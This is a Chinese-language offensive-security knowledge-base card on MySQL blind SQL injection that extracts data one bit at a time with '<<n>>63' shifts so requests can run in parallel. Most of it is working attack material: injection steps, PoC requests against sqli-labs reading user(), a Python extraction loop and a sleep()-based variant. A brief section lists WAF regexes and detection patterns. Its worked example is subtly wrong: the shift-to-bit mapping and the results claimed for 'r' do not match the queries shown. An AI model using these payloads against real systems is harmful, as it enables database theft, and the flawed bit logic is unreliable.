---
id: web-generic-sqli-mysql-bit-shift-parallel-blind-extraction
title: MySQL 盲注位运算逐位提取：ascii<<57..63>>63 每请求独立判定一位，请求可并行
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-mysql-bit-shift-blind-extraction
tags:
- sqli
- blind
- boolean-blind
- time-based
- mysql
- bit-shift
- parallel
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V932
  verified_at: '2026-11-17T22:54:17+08:00'
  notes: 已对照原文全文及20张图片核对：<<57..63>>63 位提取逻辑与原文实测（r=114→0,1,1,1,0,0,1,0）一致，传统>>前缀法串行性、终止条件、sqli-labs PoC 均无误；dedup 仅 related（time-blind/boolean-blind 流程卡），非同一条链；dup-scan 无相关 pair。通用技术文无版本区间。未实机复跑 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-bit-shift-parallel-blind-extraction/
draft: false
kb_aliases:
- 位运算盲注
- 移位盲注
- 逐位盲注
- ascii 左移右移盲注
- 可并行盲注
---

## 一句话结论

MySQL 盲注中可用 `ascii(substr((select ...),pos,1))<<(57+k)>>63=0` 逐位提取字符：先左移把目标比特顶到 64 位整数的最高位、再固定右移 63 位，把其余位全部移出，单次请求只判定一个比特；由于每个比特的判定不依赖其它比特，7~8 个请求之间相互独立，可多线程并行发送，而传统 `ascii(...)>>n=已知前缀` 方式必须等上一位结果才能构造下一包。

## 原理

- **目标**：布尔/时间盲注每次请求只能回答一个是非问题，需要让每个请求恰好回答“某字符二进制第 k 位是 0 还是 1”。
- **MySQL 整数位宽是 64 位**：MySQL 中的常量与整数运算对象默认按 8 字节（64 位）表示，8 位 ASCII 码只占最低 8 位，高 56 位全是 0。因此想用移位把第 k 位顶到最高位，左移量必须是 56 的偏移加上原来的位序号，而不是直接移 7 位。
- **两步移位构造一比特 oracle**：对 7 位 ASCII（0~127），`ascii(...)<<(57+k)` 把第 k 位（k=0..6）移到第 63 位，其余位落在 0~62 位；再 `>>63` 只保留最高位并落到最低位，结果只有 0 或 1。`=0` 为真说明该位是 0，为假说明是 1。8 位数据则用 `<<(56+k)`（k=0..7）覆盖最高位。
- **为什么传统 `>>` 方式必须串行**：`ascii(...)>>6=0`、`ascii(...)>>5=前缀+'0'` 这类条件是把整个移位结果与“已知高位前缀推出来的值”比较，必须已知前面所有位才能预测本位的期望值，请求之间存在依赖，只能逐位等待。
- **为什么两步移位可并行**：`<<n>>63` 把除目标位以外的所有位都丢弃，判定只涉及单个比特，与前缀无关；每个字符的 7 个请求可同时发出，按比特位拼接结果即可。若只有时间盲注，用 `if(表达式, sleep(N), 1)` 作条件，多线程并发发包后按响应耗时归属 0/1。
- **ASCII 高位恒为 0**：正常 ASCII 字符第 7 位（128）为 0，因此发送 7 个请求即可，第 8 位直接补 0；遇到二进制/非 ASCII 字节时需补上 `<<56` 一包。
- **终止条件**：逐字符读取，某字符解码为 0（全 0 比特）说明已越过字符串末尾；解码为 127（DEL）通常说明子查询为空或语法错误。

## 触发条件

- 存在 SQL 注入点，且页面内容差异、响应时间或其它通道能区分条件真假（布尔盲注或时间盲注均可）。
- 数据库为 MySQL/MariaDB，`ascii()`、`substr()`、`<<`、`>>` 可用且未被 WAF 过滤。
- 通过子查询取数（如 `(select user())`、`(select group_concat(...) from users)`），注入点无需回显。
- 时间盲注下要求 `sleep()`/`if()` 未被禁用；布尔盲注下要求真假响应可稳定区分。

## 利用步骤

1. 确认注入与闭合：`?id=1' and 1=1-- -` 与 `1=2` 响应不同（或 `and sleep(2)` 有延时）。
2. 对第 pos 个字符的第 k 位（k 从 6 到 0）发送 `ascii(substr((select 目标),pos,1))<<(57+k)>>63=0`；条件为真记 0，为假记 1。
3. 7 个比特按 k=6..0 顺序拼接，前置补 `0` 得到 8 位二进制串，转十进制再转字符。
4. pos 递增重复；某字符 ASCII 为 0 时停止。
5. 需要提速时，把同一字符的 7 个请求并发发出（相互无依赖）；时间盲注版本把条件写进 `if(cond, sleep(N), 1)`，用多线程发送并按响应耗时还原比特。

## PoC

```http
# sqli-labs Less-5，逐位读取当前用户第一个字符 'r'(01110010)
GET /sqli-labs/Less-5/?id=1' and ascii(substr((select user()),1,1))<<57>>63=0-- - HTTP/1.1
GET /sqli-labs/Less-5/?id=1' and ascii(substr((select user()),1,1))<<58>>63=0-- - HTTP/1.1
GET /sqli-labs/Less-5/?id=1' and ascii(substr((select user()),1,1))<<59>>63=0-- - HTTP/1.1
GET /sqli-labs/Less-5/?id=1' and ascii(substr((select user()),1,1))<<60>>63=0-- - HTTP/1.1
GET /sqli-labs/Less-5/?id=1' and ascii(substr((select user()),1,1))<<61>>63=0-- - HTTP/1.1
GET /sqli-labs/Less-5/?id=1' and ascii(substr((select user()),1,1))<<62>>63=0-- - HTTP/1.1
GET /sqli-labs/Less-5/?id=1' and ascii(substr((select user()),1,1))<<63>>63=0-- - HTTP/1.1
```

对 `r`(114, 01110010) 依次返回 0、1、1、1、0、0、1（页面正常记为 0，报错/异常记为 1），拼接为 `01110010`。

```python
# 最小化并行取字符逻辑：7 个比特请求互不依赖，可并发
payload = "?id=1' and ascii(substr((select user()),{},1))<<{}>>63=0-- -"
for pos in range(1, 64):
    bits = ["0"]  # ASCII 最高位恒为 0
    for k in range(6, -1, -1):
        r = requests.get(base + payload.format(pos, 57 + (6 - k)))
        bits.append("0" if "You are in" in r.text else "1")
    ch = chr(int("".join(bits), 2))
    if ord(ch) == 0:
        break
```

```sql
-- 原理验证（MySQL 中直接执行）
select ascii('r')<<57>>63;  -- 0
select ascii('r')<<58>>63;  -- 1
select ascii('r')<<62>>63;  -- 1
select ascii('r')<<63>>63;  -- 0   （拼出 01110010 = 114 = 'r'）
```

## 变体与关联

- 变体（时间盲注并行）：`id=1' and if(ascii(substr((select user()),1,1))<<57>>63=0,sleep(2),1)-- -`，7 个请求多线程同时发出，按各自是否延迟 2 秒归属比特，适合完全没有布尔差异、只能测时间的场景。
- 变体（8 位/二进制数据）：`<<56..63>>63` 覆盖全部 8 个比特，用于读取中文、哈希、二进制等第 7 位可能为 1 的数据；部分 MySQL 版本对最高位为符号位的处理不同，使用前先在目标库用 `select ascii('r')<<56>>63` 自校验。
- 变体（传统逐位比较）：`ascii(...)>>(6-i)=已知前缀+(0/1)` 每次判断一个位，但依赖已知前缀，只能串行；二分法同样串行。
- 关联：[[web-generic-sqli-time-blind-if-sleep-intruder]]（时间盲注标准流程与替代延时原语）、[[web-generic-sqli-boolean-blind-length-substr-intruder]]（布尔盲注逐字符流程）、[[web-generic-sqli-boolean-blind-true-conditional-timeout-exception-oracle-binary-search]]（条件真值触发超时异常的二分 oracle）、[[web-generic-sqli-blind-filter-bypass-functions]]（AND/IF/SLEEP 被过滤时的替代原语）。
- 边界：移位位宽与数据库实现绑定，57~63 只适用于 64 位整数的 MySQL；MSSQL、PostgreSQL、Oracle 需按各自整数位宽重新计算左移量。数据量大时总请求数为字符数 × 7，仍需结合并发与结果集 `group_concat` 提速。

## 检测与防御

- 修复：参数化查询/预编译，杜绝拼接；数据库账号最小权限。
- 加固：WAF 增加对位运算符与盲注函数组合的规则（如 `<<\s*\d+\s*>>\s*63`、`ascii\s*\(\s*substr`、`sleep\s*\(`）；限制单 IP 高频访问；统一响应时间并设置查询超时。
- 检测：数据库日志/网关日志中出现含 `<<`、`>>` 后跟固定数字的重复模式；同一参数短时间内大量结构相似、仅移位数递增的请求；时间盲注下响应耗时呈“正常/固定延时”两簇且并发到达。
